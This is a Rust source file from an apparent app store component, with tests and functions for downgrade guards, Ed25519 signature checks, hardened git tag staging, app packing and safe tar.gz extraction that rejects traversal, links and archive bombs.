        // Silent downgrade (allow_downgrade = false) must be rejected
        let err = guard_installed_app_overwrite(&app_dir, "astmora-studio", "2.2.2", false)
            .unwrap_err();
        assert!(err.contains("拒绝静默降级"), "got: {err}");

        // Explicit rollback (allow_downgrade = true) and upgrades are permitted when unlocked
        guard_installed_app_overwrite(&app_dir, "astmora-studio", "2.2.2", true)
            .expect("explicit rollback allowed");
        guard_installed_app_overwrite(&app_dir, "astmora-studio", "5.0.1", false)
            .expect("same version allowed");
        guard_installed_app_overwrite(&app_dir, "astmora-studio", "5.1.0", false)
            .expect("upgrade allowed");

        // source_id = local-dev blocks all store overwrites even on upgrade/rollback
        let dev_meta = MarketInstalledMeta {
            source_id: LOCAL_DEV_SOURCE_ID.to_owned(),
            source_name: "本地源码开发".to_owned(),
            version: "5.0.1".to_owned(),
            tree_sha256: None,
            installed_at: Utc::now().to_rfc3339(),
        };
        atomic_write_json(&app_dir.join(APP_STORE_META_FILENAME), &dev_meta).unwrap();
        let err = guard_installed_app_overwrite(&app_dir, "astmora-studio", "6.0.0", true)
            .unwrap_err();
        assert!(err.contains("local-dev"), "got: {err}");

        // Explicit .local-dev-lock file also blocks store overwrites
        std::fs::remove_file(app_dir.join(APP_STORE_META_FILENAME)).unwrap();
        std::fs::write(app_dir.join(LOCAL_DEV_LOCK_FILENAME), "locked\n").unwrap();
        let err = guard_installed_app_overwrite(&app_dir, "astmora-studio", "6.0.0", true)
            .unwrap_err();
        assert!(err.contains(LOCAL_DEV_LOCK_FILENAME), "got: {err}");
    }

    #[test]
    fn semver_min_and_ed25519_store_signature_checks_work() {
        assert!(semver_satisfies_min("0.1.0", "0.1.0"));
        assert!(semver_satisfies_min("0.2.0", "0.1.9"));
        assert!(semver_satisfies_min("1.0.0", "0.9.9"));
        assert!(!semver_satisfies_min("0.1.0", "0.2.0"));
        assert!(!semver_satisfies_min("0.1.0", "1.0.0"));

        let sk = astmora_mesh::identity::DeviceKeypair::generate("store-publisher").secret_key;
        let pk_str = sk.public().to_string();
        let sig = astmora_mesh::proto::sign_artifact_digest(
            &sk,
            "astmora-app-store",
            "astmora-pm@1.0.0",
            "sha256:abcdef",
        );
        verify_store_package_signature_with_key(
            Some(&pk_str),
            "astmora-app-store",
            "astmora-pm",
            "1.0.0",
            "sha256:abcdef",
            Some(&sig),
        )
        .expect("valid signature passes");
        assert!(
            verify_store_package_signature_with_key(
                Some(&pk_str),
                "astmora-app-store",
                "astmora-pm",
                "1.0.0",
                "sha256:abcdef",
                None,
            )
            .is_err(),
            "missing sig must fail closed when pubkey configured"
        );
        assert!(
            verify_store_package_signature_with_key(
                Some(&pk_str),
                "astmora-app-store",
                "astmora-pm",
                "1.0.0",
                "sha256:tampered",
                Some(&sig),
            )
            .is_err(),
            "tampered digest must fail"
        );
    }

    #[test]
    fn try_stage_from_git_tag_preserves_lf_even_when_autocrlf_is_true() {
        let tmp = tempfile::tempdir().unwrap();
        let repo = tmp.path().join("store");
        let app_dir = repo.join("apps/demo-app");
        std::fs::create_dir_all(&app_dir).unwrap();
        std::fs::write(
            app_dir.join("APP.yaml"),
            "schema_version: 1\nid: demo-app\nname: Demo\nversion: 1.0.0\n",
        )
        .unwrap();
        std::fs::write(app_dir.join("README.md"), "line1\nline2\n").unwrap();
        let expected_sha = compute_tree_sha256(&app_dir).unwrap();

        let run = |args: &[&str]| {
            let out = std::process::Command::new("git")
                .arg("-C")
                .arg(&repo)
                .args(args)
                .output()
                .unwrap();
            assert!(
                out.status.success(),
                "git {:?} failed: {}",
                args,
                String::from_utf8_lossy(&out.stderr)
            );
        };
        run(&["init", "-q"]);
        run(&["config", "user.email", "test@astmora.ai"]);
        run(&["config", "user.name", "Test"]);
        run(&["config", "core.autocrlf", "false"]);
        run(&["add", "."]);
        run(&["commit", "-q", "-m", "v1.0.0"]);
        run(&["tag", "apps/demo-app/v1.0.0"]);

        // Simulate Windows Git for Windows global/local `core.autocrlf=true`.
        run(&["config", "core.autocrlf", "true"]);

        let stage = tempfile::tempdir().unwrap();
        let staged =
            try_stage_from_git_tag(&repo, "apps/demo-app/v1.0.0", "apps/demo-app", stage.path())
                .expect("stage from tag");
        assert!(staged, "tag should be staged");

        let raw_yaml = std::fs::read(stage.path().join("APP.yaml")).unwrap();
        assert!(
            !raw_yaml.windows(2).any(|w| w == b"\r\n"),
            "staged APP.yaml must keep LF endings, got CRLF"
        );
        let actual_sha = compute_tree_sha256(stage.path()).unwrap();
        assert_eq!(actual_sha, expected_sha);
    }
}

pub(crate) fn parse_semver_triplet(raw: &str) -> Option<(u64, u64, u64)> {
    let trimmed = raw.trim().trim_start_matches('v').trim_start_matches('V');
    let core = trimmed.split(['-', '+']).next().unwrap_or(trimmed);
    let mut parts = core.split('.');
    let major = parts.next()?.parse::<u64>().ok()?;
    let minor = parts.next().unwrap_or("0").parse::<u64>().ok()?;
    let patch = parts.next().unwrap_or("0").parse::<u64>().ok()?;
    Some((major, minor, patch))
}

/// Parses a `major.minor.patch` SemVer prefix (ignoring optional leading `v` or prerelease suffix)
/// and returns `true` when `current >= min_required`.
pub(crate) fn semver_satisfies_min(current: &str, min_required: &str) -> bool {
    match (parse_semver_triplet(current), parse_semver_triplet(min_required)) {
        (Some(cur), Some(min)) => cur >= min,
        _ => true,
    }
}

/// Attempts to stage a specific `git_tag` snapshot of `rel_path` from a git-backed store repo
/// via `git show`/`git archive` into `dest_dir`, enabling multi-version install and rollback.
/// Returns `Ok(true)` when the tag exists and was staged, or `Ok(false)` if the tag does not
/// exist locally (allowing callers to fall back to working tree copy for local directory sources).
pub(crate) fn try_stage_from_git_tag(
    repo_root: &Path,
    tag: &str,
    rel_path: &str,
    dest_dir: &Path,
) -> Result<bool, String> {
    let trimmed_tag = tag.trim();
    if trimmed_tag.is_empty()
        || trimmed_tag.starts_with('-')
        || trimmed_tag.contains("..")
        || !trimmed_tag
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || matches!(b, b'.' | b'_' | b'-' | b'/'))
    {
        return Err(format!("非法的 git_tag 名称: `{trimmed_tag}`"));
    }
    let rel_clean = rel_path.trim().trim_matches('/');
    if rel_clean.is_empty() || rel_clean.contains("..") {
        return Err(format!("非法的包相对路径: `{rel_path}`"));
    }
    // Check whether the tag resolves in this local git clone; if missing in a shallow
    // remote cache clone, lazily fetch that single tag non-interactively from `origin`.
    let tag_ref = format!("refs/tags/{trimmed_tag}");
    let verify = std::process::Command::new("git")
        .arg("-C")
        .arg(repo_root)
        .args(["rev-parse", "--verify", "--quiet", &tag_ref])
        .output()
        .map_err(|e| format!("检查 git tag 失败: {e}"))?;
    if !verify.status.success() {
        let fetch_spec = format!("{tag_ref}:{tag_ref}");
        let fetched = std::process::Command::new("git")
            .arg("-C")
            .arg(repo_root)
            .args([
                "-c",
                "protocol.ext.allow=never",
                "-c",
                "protocol.file.allow=never",
                "-c",
                "core.hooksPath=/dev/null",
                "-c",
                "core.symlinks=false",
                "-c",
                "credential.helper=",
                "-c",
                "core.askPass=",
                "-c",
                "core.autocrlf=false",
                "-c",
                "core.eol=lf",
                "fetch",
                "--depth",
                "1",
                "--no-tags",
                "origin",
                &fetch_spec,
            ])
            .env("GIT_TERMINAL_PROMPT", "0")
            .env("GCM_INTERACTIVE", "never")
            .env("GIT_ASKPASS", "")
            .env("SSH_ASKPASS", "")
            .env("SSH_ASKPASS_REQUIRE", "never")
            .output();
        if !matches!(fetched, Ok(out) if out.status.success()) {
            return Ok(false);
        }
    }

    let tmp_tar = dest_dir.join(".astmora_git_tag_archive.tar");
    let archive = std::process::Command::new("git")
        .arg("-C")
        .arg(repo_root)
        .args([
            "-c",
            "protocol.ext.allow=never",
            "-c",
            "protocol.file.allow=never",
            "-c",
            "core.hooksPath=/dev/null",
            "-c",
            "core.symlinks=false",
            "-c",
            "core.autocrlf=false",
            "-c",
            "core.eol=lf",
            "archive",
            "--format=tar",
            "-o",
        ])
        .arg(&tmp_tar)
        .arg(trimmed_tag)
        .arg("--")
        .arg(rel_clean)
        .output()
        .map_err(|e| format!("导出 git tag 快照失败: {e}"))?;
    if !archive.status.success() {
        let _ = std::fs::remove_file(&tmp_tar);
        return Ok(false);
    }
    let extract_root = tempfile::tempdir().map_err(|e| format!("创建临时解压目录失败: {e}"))?;
    let untar = std::process::Command::new("tar")
        .arg("-xf")
        .arg(&tmp_tar)
        .arg("-C")
        .arg(extract_root.path())
        .output()
        .map_err(|e| format!("解压 git tag 快照失败: {e}"))?;
    let _ = std::fs::remove_file(&tmp_tar);
    if !untar.status.success() {
        return Err("解压 git tag 包快照失败".to_owned());
    }
    let staged_sub = safe_rel_path(extract_root.path(), rel_clean)?;
    copy_dir_filtered(&staged_sub, dest_dir)?;
    Ok(true)
}

/// Optional fail-closed Ed25519 signature check for App Store & Plugin Market packages.
/// Enforced whenever `ASTMORA_STORE_PUBKEY` is configured in the environment.
pub(crate) fn verify_store_package_signature_if_configured(
    domain: &str,
    pkg_id: &str,
    version: &str,
    tree_sha256: &str,
    sig_ed25519: Option<&str>,
) -> Result<(), String> {
    let pubkey_raw = std::env::var("ASTMORA_STORE_PUBKEY")
        .ok()
        .map(|s| s.trim().to_owned())
        .filter(|s| !s.is_empty());
    verify_store_package_signature_with_key(
        pubkey_raw.as_deref(),
        domain,
        pkg_id,
        version,
        tree_sha256,
        sig_ed25519,
    )
}

pub(crate) fn verify_store_package_signature_with_key(
    pubkey_raw: Option<&str>,
    domain: &str,
    pkg_id: &str,
    version: &str,
    tree_sha256: &str,
    sig_ed25519: Option<&str>,
) -> Result<(), String> {
    let Some(pk_str) = pubkey_raw.map(str::trim).filter(|s| !s.is_empty()) else {
        return Ok(());
    };
    let vk = pk_str
        .parse::<astmora_mesh::EndpointId>()
        .map_err(|e| format!("无效的 ASTMORA_STORE_PUBKEY: {e}"))?;
    let sig = sig_ed25519
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .ok_or_else(|| {
            format!(
                "包 `{pkg_id}@{version}` 缺少必需的 Ed25519 签名（已启用 ASTMORA_STORE_PUBKEY 强制验签）"
            )
        })?;
    let subject = format!("{pkg_id}@{version}");
    astmora_mesh::proto::verify_artifact_digest(&vk, domain, &subject, tree_sha256, sig)
        .map_err(|_| format!("包 `{pkg_id}@{version}` Ed25519 签名校验失败"))
}

fn sha256_hex_lower(bytes: &[u8]) -> String {
    use sha2::{Digest, Sha256};
    const HEX: &[u8; 16] = b"0123456789abcdef";
    let digest = Sha256::digest(bytes);
    let mut out = String::with_capacity(digest.len() * 2);
    for &b in digest.iter() {
        out.push(HEX[(b >> 4) as usize] as char);
        out.push(HEX[(b & 0x0f) as usize] as char);
    }
    out
}

fn should_skip_pack_entry(name: &str) -> bool {
    matches!(
        name,
        ".git"
            | "__pycache__"
            | ".DS_Store"
            | "Thumbs.db"
            | ".app-store-meta.json"
            | ".market-meta.json"
    ) || name.starts_with(".tmp-")
        || name.starts_with(".bak-")
        || name.ends_with(".pyc")
        || name.ends_with(".pyo")
}

/// Packs a local app directory (`_ai/apps/<id>/`) into a clean `.tar.gz` bundle ready for
/// uploading to Hub App Store review, rejecting symlinks and failing Zero-Trust static scan.
pub fn pack_app_dir_to_tar_gz(src_dir: &Path) -> Result<Vec<u8>, String> {
    if !src_dir.is_dir() {
        return Err(format!("应用目录不存在: {}", src_dir.display()));
    }
    let has_app_yaml = src_dir.join(astmora_app_spec::APP_MANIFEST_FILENAME).is_file();
    if !has_app_yaml {
        return Err("应用目录根目录缺少 APP.yaml，无法打包上传到应用商店".to_owned());
    }
    let scan =
        static_scan_pack(src_dir).map_err(|e| format!("打包前安全扫描失败: {e}"))?;
    if scan.blocked || !scan.passed {
        let reasons: Vec<String> = scan
            .findings
            .into_iter()
            .map(|f| format!("[{}] {}", f.rule, f.detail))
            .collect();
        return Err(format!(
            "应用未通过打包前零信任安全扫描: {}",
            reasons.join("; ")
        ));
    }

    let mut files: Vec<(String, PathBuf)> = Vec::new();
    let mut stack: Vec<(PathBuf, String)> = vec![(src_dir.to_path_buf(), String::new())];
    let mut total_bytes: u64 = 0;
    const MAX_PACK_UNCOMPRESSED: u64 = 180 * 1024 * 1024;
    const MAX_PACK_FILES: usize = 1_800;

    while let Some((dir, prefix)) = stack.pop() {
        let mut entries: Vec<_> = std::fs::read_dir(&dir)
            .map_err(|e| format!("读取应用目录 `{}` 失败: {e}", dir.display()))?
            .filter_map(|r| r.ok())
            .collect();
        entries.sort_by_key(|e| e.file_name());
        for entry in entries {
            let fname_os = entry.file_name();
            let Some(fname) = fname_os.to_str() else {
                continue;
            };
            if should_skip_pack_entry(fname) {
                continue;
            }
            let path = entry.path();
            let meta = std::fs::symlink_metadata(&path)
                .map_err(|e| format!("读取文件元数据失败 `{}`: {e}", path.display()))?;
            if meta.file_type().is_symlink() {
                continue;
            }
            let rel = if prefix.is_empty() {
                fname.to_owned()
            } else {
                format!("{prefix}/{fname}")
            };
            if meta.is_dir() {
                stack.push((path, rel));
            } else if meta.is_file() {
                total_bytes = total_bytes.saturating_add(meta.len());
                if total_bytes > MAX_PACK_UNCOMPRESSED {
                    return Err("应用目录文件总大小超过 180 MiB 限制".to_owned());
                }
                if files.len() >= MAX_PACK_FILES {
                    return Err("应用目录文件数量超过 1800 个上限".to_owned());
                }
                files.push((rel, path));
            }
        }
    }
    files.sort_by(|a, b| a.0.cmp(&b.0));

    let gz_buf = Vec::new();
    let encoder = flate2::write::GzEncoder::new(gz_buf, flate2::Compression::default());
    let mut builder = tar::Builder::new(encoder);
    for (rel, path) in files {
        builder
            .append_path_with_name(&path, &rel)
            .map_err(|e| format!("写入压缩包条目 `{rel}` 失败: {e}"))?;
    }
    let encoder = builder
        .into_inner()
        .map_err(|e| format!("封包 tar 失败: {e}"))?;
    let archive = encoder
        .finish()
        .map_err(|e| format!("gzip 压缩完成失败: {e}"))?;
    if archive.len() > 50 * 1024 * 1024 {
        return Err("打包后的 .tar.gz 体积超过 50 MiB 上限".to_owned());
    }
    Ok(archive)
}

/// Safely extracts a `.tar.gz` app archive into `dest_root`, rejecting path traversal,
/// symlinks/hardlinks, and tar bombs. Returns the directory containing `APP.yaml`.
fn extract_tar_gz_safely(bytes: &[u8], dest_root: &Path) -> Result<PathBuf, String> {
    use std::io::Read;
    use std::path::Component;
    use tar::EntryType;

    const MAX_ENTRIES: usize = 2_000;
    const MAX_UNCOMPRESSED: u64 = 200 * 1024 * 1024;

    let decoder = flate2::read::GzDecoder::new(bytes);
    let mut archive = tar::Archive::new(decoder);
    let entries = archive
        .entries()
        .map_err(|e| format!("解析 .tar.gz 压缩包失败: {e}"))?;

    let mut count = 0usize;
    let mut total = 0u64;
    for entry_res in entries {
        count += 1;
        if count > MAX_ENTRIES {
            return Err("压缩包文件数量超过安全上限".to_owned());
        }
        let mut entry = entry_res.map_err(|e| format!("读取压缩包条目失败: {e}"))?;
        let et = entry.header().entry_type();
        match et {
            EntryType::Regular
            | EntryType::Continuous
            | EntryType::Directory
            | EntryType::GNULongName
            | EntryType::GNULongLink
            | EntryType::XHeader
            | EntryType::XGlobalHeader => {}
            EntryType::Symlink | EntryType::Link => {
                return Err("安全策略拒绝包含软链接/硬链接的应用包".to_owned());
            }
            other => {
                return Err(format!("拒绝包含特殊文件类型 ({other:?}) 的应用包"));
            }
        }
        let raw_path = entry
            .path()
            .map_err(|e| format!("读取压缩包路径失败: {e}"))?
            .into_owned();
        let mut rel = PathBuf::new();
        for comp in raw_path.components() {
            match comp {
                Component::CurDir => {}
                Component::Normal(seg) => {
                    let s = seg
                        .to_str()
                        .ok_or_else(|| "压缩包内包含非 UTF-8 文件名".to_owned())?;
                    if s.is_empty() || s.contains('\0') || s.contains('\\') {
                        return Err(format!("压缩包内包含非法路径分量 `{s}`"));
                    }
                    rel.push(s);
                }
                Component::ParentDir | Component::RootDir | Component::Prefix(_) => {
                    return Err(format!(
                        "压缩包包含越界路径 `{}`",
                        raw_path.display()
                    ));
                }
            }
        }
        if rel.as_os_str().is_empty() {
            continue;
        }
        let out_path = dest_root.join(&rel);
        if et.is_dir() {
            std::fs::create_dir_all(&out_path)
                .map_err(|e| format!("创建目录失败 `{}`: {e}", out_path.display()))?;
        } else if et.is_file() {
            let size = entry.header().size().unwrap_or(0);
            total = total.saturating_add(size);
            if total > MAX_UNCOMPRESSED {
                return Err("解压后文件总大小超过 200 MiB 安全上限".to_owned());
            }
            if let Some(parent) = out_path.parent() {
                std::fs::create_dir_all(parent)
                    .map_err(|e| format!("创建父目录失败 `{}`: {e}", parent.display()))?;
            }
            let mut buf = Vec::with_capacity(size.min(16 * 1024 * 1024) as usize);
            entry
                .by_ref()
                .take(MAX_UNCOMPRESSED.saturating_add(1))
                .read_to_end(&mut buf)
                .map_err(|e| format!("读取压缩包文件 `{}` 失败: {e}", rel.display()))?;
            std::fs::write(&out_path, &buf)
                .map_err(|e| format!("写入解压文件 `{}` 失败: {e}", out_path.display()))?;
        }
    }

    if dest_root
        .join(astmora_app_spec::APP_MANIFEST_FILENAME)
        .is_file()
    {
        return Ok(dest_root.to_path_buf());
    }
    // Fallback: single top-level directory containing APP.yaml
    let mut dirs = Vec::new();
    if let Ok(rd) = std::fs::read_dir(dest_root) {
        for ent in rd.flatten() {
            let p = ent.path();
            if p.is_dir() {
                dirs.push(p);
            }
        }
    }
    if dirs.len() == 1
        && dirs[0]
            .join(astmora_app_spec::APP_MANIFEST_FILENAME)
            .is_file()
    {
        return Ok(dirs.remove(0));
    }
    Err("解压后的应用包缺少 APP.yaml 清单文件".to_owned())
}
